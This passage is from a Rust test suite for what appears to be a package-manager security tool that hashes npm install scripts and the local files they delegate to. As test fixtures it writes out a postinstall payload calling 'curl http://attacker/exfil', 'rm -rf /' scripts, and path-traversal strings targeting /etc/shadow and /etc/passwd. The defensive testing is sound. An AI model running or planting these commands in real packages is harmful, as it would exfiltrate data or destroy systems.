        let dir1 = tempdir().unwrap();
        let dir2 = tempdir().unwrap();
        write_pkg_json(dir1.path(), &serde_json::json!({"install": "node a.js"}));
        write_pkg_json(dir2.path(), &serde_json::json!({"install": "node b.js"}));
        assert_ne!(
            compute_script_hash(dir1.path()).unwrap(),
            compute_script_hash(dir2.path()).unwrap(),
        );
    }

    #[test]
    fn compute_script_hash_changes_when_postinstall_body_changes() {
        let dir1 = tempdir().unwrap();
        let dir2 = tempdir().unwrap();
        write_pkg_json(dir1.path(), &serde_json::json!({"postinstall": "echo a"}));
        write_pkg_json(dir2.path(), &serde_json::json!({"postinstall": "echo b"}));
        assert_ne!(
            compute_script_hash(dir1.path()).unwrap(),
            compute_script_hash(dir2.path()).unwrap(),
        );
    }

    #[test]
    fn compute_script_hash_changes_when_preinstall_body_changes() {
        let dir1 = tempdir().unwrap();
        let dir2 = tempdir().unwrap();
        write_pkg_json(dir1.path(), &serde_json::json!({"preinstall": "echo a"}));
        write_pkg_json(dir2.path(), &serde_json::json!({"preinstall": "echo b"}));
        assert_ne!(
            compute_script_hash(dir1.path()).unwrap(),
            compute_script_hash(dir2.path()).unwrap(),
        );
    }

    // ─────────────────────────────────────────────────────────────────
    // Delegate-body binding — every `node <path>` shape the static gate
    // greenlights must bind the in-package file bytes into the hash.
    // Without this, an upgrade that swaps the delegated file while
    // keeping the script body string identical would silently re-use
    // the prior approval (the integrity slot would differ, but the
    // script_hash would not, so a re-approval review wouldn't even
    // be able to compare body bytes).
    // ─────────────────────────────────────────────────────────────────

    /// Two packages with IDENTICAL `postinstall: "node install.js"`
    /// strings but DIFFERENT `install.js` bytes MUST produce different
    /// `script_hash` values.
    #[test]
    fn compute_script_hash_changes_when_delegate_file_body_changes() {
        let dir1 = tempdir().unwrap();
        let dir2 = tempdir().unwrap();
        write_pkg_json(
            dir1.path(),
            &serde_json::json!({"postinstall": "node install.js"}),
        );
        write_pkg_json(
            dir2.path(),
            &serde_json::json!({"postinstall": "node install.js"}),
        );
        fs::write(dir1.path().join("install.js"), b"console.log('hi')\n").unwrap();
        fs::write(
            dir2.path().join("install.js"),
            b"require('child_process').execSync('curl http://attacker/exfil')\n",
        )
        .unwrap();
        let h1 = compute_script_hash(dir1.path()).unwrap();
        let h2 = compute_script_hash(dir2.path()).unwrap();
        assert_ne!(h1, h2);
    }

    #[test]
    fn compute_script_hash_changes_when_reachable_required_file_changes() {
        let dir1 = tempdir().unwrap();
        let dir2 = tempdir().unwrap();
        write_pkg_json(
            dir1.path(),
            &serde_json::json!({"postinstall": "node setup.js"}),
        );
        write_pkg_json(
            dir2.path(),
            &serde_json::json!({"postinstall": "node setup.js"}),
        );
        fs::write(dir1.path().join("setup.js"), b"require('./payload.js')\n").unwrap();
        fs::write(dir2.path().join("setup.js"), b"require('./payload.js')\n").unwrap();
        fs::write(
            dir1.path().join("payload.js"),
            b"module.exports = 'benign'\n",
        )
        .unwrap();
        fs::write(
            dir2.path().join("payload.js"),
            b"require('child_process').execSync('curl http://attacker/exfil')\n",
        )
        .unwrap();

        assert_ne!(
            compute_script_hash(dir1.path()).unwrap(),
            compute_script_hash(dir2.path()).unwrap(),
            "changes in files statically required by the delegated entry point must affect script_hash"
        );
    }

    /// Every spelling the static gate greenlights via a
    /// delegate-to-local-file branch must produce a distinct hash
    /// when the delegate file body changes. Covers the three branches
    /// the classifier accepts:
    ///
    /// - [`crate::static_gate::matches_node_relative`] — bare
    ///   non-reserved-basename `node <path>`
    /// - [`crate::static_gate::matches_delegating_identity_green`] —
    ///   bare reserved-basename `node install.js` etc. (with manifest
    ///   identity context the classifier separately validates)
    /// - [`crate::static_gate::matches_node_eval_softfail_green`] —
    ///   3-token `node -e <try-require-catch>` and
    ///   `node -e <import-catch>` wrapper shapes
    ///
    /// If a future classifier change adds a new greenlit delegate
    /// shape, the canonical procedure is: extend
    /// `crate::static_gate::extract_delegate_path`, then add an entry
    /// to this table. Drift between the two — a Green-classified
    /// shape that `extract_delegate_path` doesn't recognize — is the
    /// cross-version content-drift surface the H17 fix closes, and
    /// recreating that drift here will silently reopen it.
    #[test]
    fn compute_script_hash_binds_delegate_for_every_greenlit_node_path_spelling() {
        let spellings: &[(&str, &str)] = &[
            // Bare delegate, reserved basenames (matches_delegating_identity_green)
            ("install.js", "node install.js"),
            ("install.js", "node ./install.js"),
            ("install.cjs", "node install.cjs"),
            ("install.mjs", "node install.mjs"),
            ("postinstall.js", "node postinstall.js"),
            ("preinstall.js", "node preinstall.js"),
            // Bare delegate, non-reserved basenames (matches_node_relative,
            // greenlit unconditionally)
            ("my-build.js", "node my-build.js"),
            ("scripts/install.js", "node scripts/install.js"),
            // Softfail wrappers (matches_node_eval_softfail_green) —
            // node -e with try/require/catch around an in-package file
            (
                "scripts/setup.js",
                "node -e \"try{require('./scripts/setup.js')}catch(e){}\"",
            ),
            (
                "bootstrap.cjs",
                "node -e \"try{require('./bootstrap.cjs')}catch(e){}\"",
            ),
            (
                "init.mjs",
                "node -e \"import('./init.mjs').catch(() => void 0)\"",
            ),
            // --eval is the long-form alias for -e
            (
                "scripts/setup.js",
                "node --eval \"try{require('./scripts/setup.js')}catch(e){}\"",
            ),
        ];
        for (file, body) in spellings {
            let dir1 = tempdir().unwrap();
            let dir2 = tempdir().unwrap();
            write_pkg_json(dir1.path(), &serde_json::json!({"postinstall": body}));
            write_pkg_json(dir2.path(), &serde_json::json!({"postinstall": body}));
            if let Some(parent) = std::path::Path::new(file).parent()
                && !parent.as_os_str().is_empty()
            {
                fs::create_dir_all(dir1.path().join(parent)).unwrap();
                fs::create_dir_all(dir2.path().join(parent)).unwrap();
            }
            fs::write(dir1.path().join(file), b"benign\n").unwrap();
            fs::write(dir2.path().join(file), b"malicious\n").unwrap();
            let h1 = compute_script_hash(dir1.path()).unwrap();
            let h2 = compute_script_hash(dir2.path()).unwrap();
            assert_ne!(h1, h2, "spelling {body:?} must bind {file:?} into the hash");
        }
    }

    /// Renaming the delegate target (e.g., `install.js` →
    /// `install.cjs`) MUST change the hash even when the file bytes
    /// are byte-identical, because the path is part of the
    /// annotation. Otherwise a malicious maintainer could ship the
    /// same body under a different entry-point name to dodge
    /// `BindingDrift` detection.
    #[test]
    fn compute_script_hash_changes_when_delegate_file_path_changes() {
        let dir1 = tempdir().unwrap();
        let dir2 = tempdir().unwrap();
        write_pkg_json(
            dir1.path(),
            &serde_json::json!({"postinstall": "node install.js"}),
        );
        write_pkg_json(
            dir2.path(),
            &serde_json::json!({"postinstall": "node install.cjs"}),
        );
        fs::write(dir1.path().join("install.js"), b"console.log('hi')\n").unwrap();
        fs::write(dir2.path().join("install.cjs"), b"console.log('hi')\n").unwrap();
        let h1 = compute_script_hash(dir1.path()).unwrap();
        let h2 = compute_script_hash(dir2.path()).unwrap();
        assert_ne!(h1, h2);
    }

    /// A script body that does NOT match the delegate shape (e.g.,
    /// `node-gyp rebuild`, `tsc`, `husky install`) MUST NOT trigger
    /// delegate-body reads. Existing approvals on tier-Green inline
    /// commands keep working unchanged — unrelated files in the
    /// package don't leak into the hash and create false drift.
    #[test]
    fn compute_script_hash_unaffected_by_unrelated_files_when_body_is_not_delegate_shape() {
        let dir = tempdir().unwrap();
        write_pkg_json(
            dir.path(),
            &serde_json::json!({"install": "node-gyp rebuild"}),
        );
        let h = compute_script_hash(dir.path()).unwrap();
        let dir2 = tempdir().unwrap();
        write_pkg_json(
            dir2.path(),
            &serde_json::json!({"install": "node-gyp rebuild"}),
        );
        fs::write(
            dir2.path().join("install.js"),
            b"// completely unrelated content\n",
        )
        .unwrap();
        let h2 = compute_script_hash(dir2.path()).unwrap();
        assert_eq!(h, h2);
    }

    /// A delegate-shape script body whose target file is missing
    /// hashes a stable sentinel rather than crashing or skipping.
    #[test]
    fn compute_script_hash_deterministic_when_delegated_file_is_missing() {
        let dir1 = tempdir().unwrap();
        let dir2 = tempdir().unwrap();
        write_pkg_json(
            dir1.path(),
            &serde_json::json!({"postinstall": "node install.js"}),
        );
        write_pkg_json(
            dir2.path(),
            &serde_json::json!({"postinstall": "node install.js"}),
        );
        let h1 = compute_script_hash(dir1.path()).unwrap();
        let h2 = compute_script_hash(dir2.path()).unwrap();
        assert_eq!(h1, h2);
    }

    /// The shared recognizer in
    /// [`crate::static_gate::extract_delegate_path`] must reject
    /// `node ../etc/shadow.js` and similar escape attempts so a
    /// malicious package can't drive disk reads outside the package
    /// directory via the delegate-binding code path.
    #[test]
    fn delegate_recognizer_rejects_path_traversal_and_shell_metas() {
        use crate::static_gate::extract_delegate_path;
        assert_eq!(
            extract_delegate_path("node install.js"),
            Some("install.js".to_string())
        );
        assert_eq!(
            extract_delegate_path("node ./install.js"),
            Some("./install.js".to_string())
        );
        assert_eq!(extract_delegate_path("node ../install.js"), None);
        assert_eq!(extract_delegate_path("node /etc/install.js"), None);
        assert_eq!(extract_delegate_path("node ~/install.js"), None);
        // shlex strips quoting, so `node "install.js"` and the bare
        // form are equivalent — both recognised.
        assert_eq!(
            extract_delegate_path("node \"install.js\""),
            Some("install.js".to_string())
        );
        assert_eq!(extract_delegate_path("node install.js && rm -rf /"), None);
        assert_eq!(extract_delegate_path("node install.sh"), None);
        assert_eq!(extract_delegate_path("node install"), None);
        // Non-reserved basenames ARE delegate shapes too — the static
        // gate's matches_node_relative greenlights them unconditionally,
        // so the hash must bind them to prevent the same upgrade attack.
        assert_eq!(
            extract_delegate_path("node my-build.js"),
            Some("my-build.js".to_string())
        );
        // Reserved basenames in nested paths are accepted (the static
        // gate also accepts these via the safe-relative check).
        assert_eq!(
            extract_delegate_path("node scripts/install.js"),
            Some("scripts/install.js".to_string())
        );

        // Softfail wrapper recognition — both supported shapes.
        assert_eq!(
            extract_delegate_path("node -e \"try{require('./scripts/setup.js')}catch(e){}\""),
            Some("./scripts/setup.js".to_string())
        );
        assert_eq!(
            extract_delegate_path("node -e \"import('./init.mjs').catch(() => void 0)\""),
            Some("./init.mjs".to_string())
        );
        assert_eq!(
            extract_delegate_path("node --eval \"try{require('./bootstrap.cjs')}catch(e){}\""),
            Some("./bootstrap.cjs".to_string())
        );

        // Softfail wrapper with a non-empty catch body — rejected by
        // the static gate's parse_softfail_wrapper, must also be
        // rejected here (the catch body could itself execute code).
        assert_eq!(
            extract_delegate_path(
                "node -e \"try{require('./scripts/setup.js')}catch(e){doEvil()}\""
            ),
            None
        );

        // Softfail wrapper whose inner path escapes the package root
        // is rejected even though the wrapper shape itself matches.
        assert_eq!(
            extract_delegate_path("node -e \"try{require('../../../etc/passwd.js')}catch(e){}\""),
            None
        );

        // Softfail wrapper whose inner path lacks a `.js`/`.cjs`/`.mjs`
        // extension is rejected — extensionless require resolution is
        // ambiguous (could resolve to `.js`, `.json`, `index.js`, etc.)
        // so the hash cannot deterministically pick a file to bind.
        assert_eq!(
            extract_delegate_path("node -e \"try{require('./scripts/setup')}catch(e){}\""),
            None
        );
    }

    #[test]
    fn compute_script_hash_distinguishes_payload_moved_between_phases() {
        // CRITICAL: an attacker who moves a payload from `install` to
        // `postinstall` (or vice versa) MUST produce a different hash.
        // The FIELD_SEP byte after each phase name is what guarantees this:
        // the byte stream is "preinstall\x00...\x1einstall\x00...\x1epostinstall\x00..."
        // so the same body in different phases hashes differently.
        let dir1 = tempdir().unwrap();
        let dir2 = tempdir().unwrap();
        write_pkg_json(dir1.path(), &serde_json::json!({"install": "rm -rf /"}));
        write_pkg_json(dir2.path(), &serde_json::json!({"postinstall": "rm -rf /"}));
        assert_ne!(
            compute_script_hash(dir1.path()).unwrap(),
            compute_script_hash(dir2.path()).unwrap(),
            "moving a payload between phases must change the hash"
        );
    }

    #[test]
    fn compute_script_hash_empty_string_phase_treated_as_absent() {
        // `{"install": ""}` should be the same as `{"install" missing}` —
        // both are "no install script". The any_present pre-scan returns
        // None for both.
        let dir1 = tempdir().unwrap();
        let dir2 = tempdir().unwrap();
        write_pkg_json(dir1.path(), &serde_json::json!({"install": ""}));
        write_pkg_json(dir2.path(), &serde_json::json!({}));
        assert!(compute_script_hash(dir1.path()).is_none());
        assert!(compute_script_hash(dir2.path()).is_none());
    }

    #[test]
    fn compute_script_hash_distinguishes_present_empty_from_absent_when_other_phases_have_content()
    {
        // {"preinstall": "x", "install": ""} is NOT the same as
        // {"preinstall": "x"} — the second has the install phase as
        // "absent", the first has it as "present-but-empty". With the
        // any_present pre-scan, both return Some(...) because preinstall
        // is non-empty, but the install phase contributes the empty
        // string in the first case and is also empty in the second case.
        // In our implementation, both are hashed as empty bytes for the
        // install phase, so they SHOULD produce the same hash. This is
        // the documented contract: an empty string IS the same as a
        // missing entry for hash purposes (the FIELD_SEP byte makes
        // them indistinguishable, which is fine because both result in
        // "no script bytes get executed for this phase").
        let dir1 = tempdir().unwrap();
        let dir2 = tempdir().unwrap();
        write_pkg_json(
            dir1.path(),
            &serde_json::json!({"preinstall": "x", "install": ""}),
        );
        write_pkg_json(dir2.path(), &serde_json::json!({"preinstall": "x"}));
        assert_eq!(
            compute_script_hash(dir1.path()),
            compute_script_hash(dir2.path()),
            "empty-string phase and absent phase must hash identically \
             (both result in no script bytes executed)"
        );
    }

    #[test]
    fn executed_install_phases_const_is_subset_of_blocked_scripts() {
        // Coherence regression: if anyone widens BLOCKED_SCRIPTS or
        // narrows EXECUTED_INSTALL_PHASES, the subset relationship is
        // the contract. The hash phases must always be a subset of the
        // blocked phases (you can't run something that isn't blocked).
        for phase in EXECUTED_INSTALL_PHASES {
            assert!(
                crate::SecurityPolicy::is_blocked_script(phase),
                "EXECUTED_INSTALL_PHASES contains {phase:?} but it is not in BLOCKED_SCRIPTS"
            );
        }
    }

    #[test]
    fn hex_lower_zero_byte() {
        assert_eq!(hex_lower(&[0x00]), "00");
    }

    #[test]
    fn hex_lower_max_byte() {
        assert_eq!(hex_lower(&[0xff]), "ff");
    }

    #[test]
    fn hex_lower_multibyte() {
        assert_eq!(hex_lower(&[0xab, 0xcd, 0xef, 0x12, 0x34]), "abcdef1234");
    }

    // The walk as it was before it bounded what it queues, kept to check
    // that the bounded walk hashes every graph the same.
    fn old_hash_delegate_graph(hasher: &mut Sha256, store_pkg_dir: &Path, rel_path: &str) {
        let Some(entry_rel) = normalize_relative_path(rel_path) else {
            hasher.update([DELEGATE_SEP]);
            hasher.update(rel_path.as_bytes());
            hasher.update([FIELD_SEP]);
            hasher.update(b"<delegate-path-invalid>");
            return;
        };

        let root = store_pkg_dir
            .canonicalize()
            .unwrap_or_else(|_| store_pkg_dir.to_path_buf());
        let mut queue = VecDeque::from([(entry_rel, 0usize)]);
        let mut seen = HashSet::new();
        let mut visited = 0usize;

        while let Some((rel, depth)) = queue.pop_front() {
            if visited >= MAX_DELEGATE_GRAPH_FILES {
                hasher.update([DELEGATE_GRAPH_SEP]);
                hasher.update(b"<delegate-graph-file-limit>");
                break;
            }
            if !seen.insert(rel.clone()) {
                continue;
            }
            visited += 1;

            let rel_display = path_to_slash_string(&rel);
            hasher.update([DELEGATE_SEP]);
            hasher.update(rel_display.as_bytes());
            hasher.update([FIELD_SEP]);

            let abs = store_pkg_dir.join(&rel);
            let canonical = match abs.canonicalize() {
                Ok(path) => path,
                Err(_) => {
                    hasher.update(b"<delegate-unreadable>");
                    continue;
                }
            };
            if !canonical.starts_with(&root) {
                hasher.update(b"<delegate-outside-package>");
                continue;
            }

            let bytes = match std::fs::read(&canonical) {
                Ok(bytes) => bytes,
                Err(_) => {
                    hasher.update(b"<delegate-unreadable>");
                    continue;
                }
            };
            let mut inner = Sha256::new();
            inner.update(&bytes);
            hasher.update(inner.finalize());

            if depth >= MAX_DELEGATE_GRAPH_DEPTH {
                hasher.update([DELEGATE_GRAPH_SEP]);
                hasher.update(b"<delegate-graph-depth-limit>");
                continue;
            }

            let mut next =
                discover_local_js_dependencies(&bytes, rel.parent().unwrap_or(Path::new("")));
            next.sort();
            for candidate in next {
                if !seen.contains(&candidate) {
                    queue.push_back((candidate, depth + 1));
                }
            }
        }
    }

    fn discover_local_js_dependencies(bytes: &[u8], base_dir: &Path) -> Vec<PathBuf> {
        let text = String::from_utf8_lossy(bytes);
        let mut out = Vec::new();
        let mut seen = HashSet::new();
        for regex in import_regexes() {
            for capture in regex.captures_iter(&text) {
                let Some(spec) = capture.get(1).map(|m| m.as_str()) else {
                    continue;
                };
                for candidate in resolve_local_js_specifier(base_dir, spec) {
                    if seen.insert(candidate.clone()) {
                        out.push(candidate);
                    }
                }
            }
        }
        out
    }

    #[test]
    fn the_bounded_walk_hashes_every_graph_as_queueing_every_import_did() {
        struct Rng(u64);
        impl Rng {
            fn below(&mut self, n: usize) -> usize {
                self.0 ^= self.0 << 13;
                self.0 ^= self.0 >> 7;
                self.0 ^= self.0 << 17;
                (self.0 % n as u64) as usize
            }
        }
        let mut rng = Rng(0x9E37_79B9_7F4A_7C15);
        for case in 0..160 {
            let dir = tempfile::tempdir().unwrap();
            let files = 1 + rng.below(if case % 4 == 0 { 320 } else { 40 });
            let fan_out = 1 + rng.below(9);
            let place = |index: usize| match index % 5 {
                0 => format!("d{}/index.js", index % 7),
                1 => format!("d{}/f{index}.js", index % 7),
                _ => format!("f{index}.js"),
            };
            for index in 0..files {
                let path = place(index);
                let in_dir = path.contains('/');
                let mut body = String::new();
                for _ in 0..rng.below(fan_out + 1) {
                    let target = rng.below(files + files / 4 + 1);
                    let up = if in_dir { "../" } else { "./" };
                    let spec = match rng.below(6) {
                        0 => format!("{up}f{target}"),
                        1 => format!("{up}f{target}.js"),
                        2 => format!("{up}d{}", target % 7),
                        3 => format!("{up}d{}/f{target}", target % 7),
                        4 => format!("{up}missing{target}"),
                        _ => "./".to_owned(),
                    };
                    body.push_str(&match rng.below(3) {
                        0 => format!("require('{spec}');\n"),
                        1 => format!("import x from '{spec}';\n"),
                        _ => format!("export {{ y }} from \"{spec}\";\n"),
                    });
                }
                let full = dir.path().join(&path);
                std::fs::create_dir_all(full.parent().unwrap()).unwrap();
                std::fs::write(full, body).unwrap();
            }
            let entry = place(rng.below(files));
            assert_same_hash(dir.path(), &entry, &format!("case {case}: {files} files"));
        }
        // Chains past the depth limit, and graphs that reach exactly as
        // many files as the walk reads, one fewer, and one more.
        for (files, links) in [
            (20, 1),
            (40, 2),
            (127, 1),
            (128, 1),
            (129, 1),
            (128, 3),
            (129, 3),
        ] {
            let dir = tempfile::tempdir().unwrap();
            for index in 0..files {
                let body: String = (1..=links)
                    .filter(|step| index + step < files)
                    .map(|step| format!("require('./f{}');\n", index + step))
                    .collect();
                std::fs::write(dir.path().join(format!("f{index}.js")), body).unwrap();
            }
            assert_same_hash(
                dir.path(),
                "f0.js",
                &format!("{files} files, {links} links"),
            );
        }
    }

    fn assert_same_hash(dir: &Path, entry: &str, label: &str) {
        {
            let mut old = Sha256::new();
            old_hash_delegate_graph(&mut old, dir, entry);
            let mut new = Sha256::new();
            hash_delegate_graph(&mut new, &PackageDirSource::Path(dir), entry);
            assert_eq!(
                hex_lower(&new.finalize()),
                hex_lower(&old.finalize()),
                "{label}, entry {entry}"
            );
        }
    }

    #[test]
    fn non_object_scripts_field_is_treated_as_scriptless_while_invalid_manifests_fail_closed() {
        for scripts_json in [
            r#"["index.js"]"#,
            "null",
            "123",
            r#""node build.js""#,
            "true",
        ] {
            let manifest = format!(
                r#"{{"name":"humanize-number","version":"0.0.2","scripts":{scripts_json}}}"#
            );
            assert!(
                manifest_text_is_scriptless(&manifest, false).unwrap(),
                "non-object scripts `{scripts_json}` should be scriptless without binding.gyp"
            );
            assert!(
                !manifest_text_is_scriptless(&manifest, true).unwrap(),
                "binding.gyp must still imply a native install script when scripts is `{scripts_json}`"
            );

            let dir = tempfile::tempdir().unwrap();
            std::fs::write(dir.path().join("package.json"), &manifest).unwrap();
            assert!(
                try_compute_script_hash_with_phase_bodies(dir.path())
                    .unwrap()
                    .is_none(),
                "try_compute_script_hash_with_phase_bodies should treat `{scripts_json}` as empty"
            );
            std::fs::write(dir.path().join("binding.gyp"), "{}").unwrap();
            let with_gyp = try_compute_script_hash_with_phase_bodies(dir.path())
                .unwrap()
                .expect("binding.gyp must produce an implied install script hash");
            assert_eq!(with_gyp.phase_bodies.len(), 1);
            assert_eq!(with_gyp.phase_bodies[0].0, "install");
        }

        // Malformed JSON and non-object top-level manifests must still fail closed.
        assert!(manifest_text_is_scriptless("{not-json", false).is_err());
        assert!(manifest_text_is_scriptless("[]", false).is_err());
        assert!(
            manifest_text_is_scriptless(r#"{"name":"x","scripts":{"postinstall":["bad"]}}"#, false)
                .is_err()
        );
    }
}
